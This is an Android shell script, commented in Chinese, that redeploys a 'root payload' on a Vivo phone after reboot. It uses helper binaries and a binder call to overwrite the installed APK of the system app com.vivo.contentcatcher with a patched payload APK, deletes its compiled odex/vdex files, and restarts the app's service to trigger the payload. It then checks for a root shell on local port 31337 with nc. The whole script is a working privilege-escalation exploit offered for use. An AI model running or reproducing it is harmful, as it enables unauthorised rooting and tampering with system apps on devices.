#!/system/bin/sh
# 重新部署 root payload（重启后使用）
# 依赖：/data/local/tmp/argvhold  /data/local/tmp/bcall4  /data/local/tmp/tiny.bin
#      /data/local/tmp/base_patched2.apk （= root_payload.apk）
D=/data/user/0/com.vivo.contentcatcher
DST=$(pm path com.vivo.contentcatcher 2>/dev/null | sed 's/package://')
[ -z "$DST" ] && DST=/data/app/com.vivo.contentcatcher-7QZCH5ofiL4bbZBEHmGObA==/base.apk
echo "DST=$DST"

echo "=== 1) write base.apk"
/data/local/tmp/argvhold /data/local/tmp/base_patched2.apk &
P=$!
sleep 2
/data/local/tmp/bcall4 rms - 20 i$P i0 p/proc/$P/cmdline,$DST 2>&1 | grep -E "i32\[2\]"
kill $P 2>/dev/null
ls -l "$DST"

echo "=== 2) drop stale oat/vdex"
for F in app_apk/oat/arm64/subject.odex app_apk/oat/arm64/subject.vdex; do
  [ -f "$D/$F" ] || continue
  /data/local/tmp/argvhold /data/local/tmp/tiny.bin &
  P=$!
  sleep 1
  /data/local/tmp/bcall4 rms - 20 i$P i0 p/proc/$P/cmdline,$D/$F 2>&1 | grep -E "i32\[2\]" | sed "s|^|$F |"
  kill $P 2>/dev/null
done

echo "=== 3) trigger"
am force-stop com.vivo.contentcatcher
sleep 1
logcat -c
am startservice -n com.vivo.contentcatcher/.components.CatcherService
sleep 30

echo "=== payload logs:"
logcat -d -s CCPAYLOAD 2>/dev/null | head -80
echo "=== root shell check:"
(echo 'id'; sleep 2) | toybox nc -w 4 127.0.0.1 31337 2>&1 | head -3
